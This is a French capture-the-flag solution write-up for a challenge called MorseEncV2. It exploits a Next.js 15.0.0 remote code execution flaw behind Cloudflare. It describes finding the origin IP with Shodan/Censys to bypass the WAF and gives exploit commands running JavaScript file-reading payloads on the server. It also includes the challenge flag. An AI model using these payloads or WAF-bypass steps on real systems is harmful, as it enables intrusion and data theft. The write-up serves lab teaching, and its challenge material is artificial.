# MorseEncV2 - Solution

## Description

En analysant le code source (via `package.json` ou les headers HTTP), on peut voir que la dépendance `next` version 15.0.0 est utilisée. Cette version de NextJS est vulnérable à React2Shell (CVE-2025-55182) qui permet l'exécution de code à distance (RCE).

## Complexité ajoutée

Ce défi ajoute 2 couches de complexité:
1. L'application vulnérable est derrière Cloudflare qui bloque les requêtes malicieuses.
2. L'application vulnérable fonctionne dans une image docker "distroless" qui contient seulement l'exécutable de NodeJS. Il faut donc avoir un payload 100% en Javascript.

## Résolution

### Étape 1 — Cloudflare WAF bypass

Pour contourner le WAF de Cloudflare, il suffit de ne simplement pas parler à l'application à travers Cloudflare. En utilisant des outils d'agrégation web tel que `censys` ou `shodan`, il est possible de chercher le titre de la page `MorseEncV2 - Encodeur de Code Morse` et de trouver l'adresse IP directe du serveur.

### Étape 2 — Lire le code source via RCE

L'image est distroless (pas de shell) et le runtime RSC de Next.js 15 utilise un scope ESM où `require` n'est pas défini. Par contre, Node.js 22 expose `process.getBuiltinModule()` qui fonctionne dans tous les contextes, incluant `eval`. On utilise la RCE pour explorer le système de fichiers et lire le code du server action compilé:

```bash
# Lister les fichiers du serveur
python3 exploit.py https://IP_DIRECTE 'process.getBuiltinModule(`fs`).readdirSync(`/app`).join(` - `)'

# Extraire le code du server en plusieurs morceux (contient la passphrase, l'algo et le mapping morse)
python3 exploit.py https://IP_DIRECTE 'process.getBuiltinModule(`fs`).readFileSync(`/app/.next/server/app/page.js`,`base64`).slice(0,60000)' > part_1
python3 exploit.py https://IP_DIRECTE 'process.getBuiltinModule(`fs`).readFileSync(`/app/.next/server/app/page.js`,`base64`).slice(60000)' > part_2
cat part_1 part_2 | base64 -d > page.js
```

Dans le code source, on découvre:
- **Algorithme:** AES-256-CBC
- **Passphrase:** `super_mot_de_passe_secret_et_beaucoup_trop_long_pour_deviner`
- **Dérivation:** `SHA-256(PASSPHRASE)` pour la clé, dernier 16 bits pour l'IV
- **Pipeline:** texte → AES encrypt → base64url → morse secret
- **Mapping morse secret:** A-Z, a-z, 0-9, `-`, `_` avec des patterns mélangés (minuscules = patterns de 6 symboles)

### Étape 3 — Décoder le message intercepté

Pour décoder, on inverse les étapes:
1. Morse secret → base64url
2. Base64url → AES-256-CBC decrypt avec la clé dérivée → `DCI{thanks_for_nothing_cloudflare_aadf463fb249e4e3}`

## Flag

`DCI{thanks_for_nothing_cloudflare_aadf463fb249e4e3}`
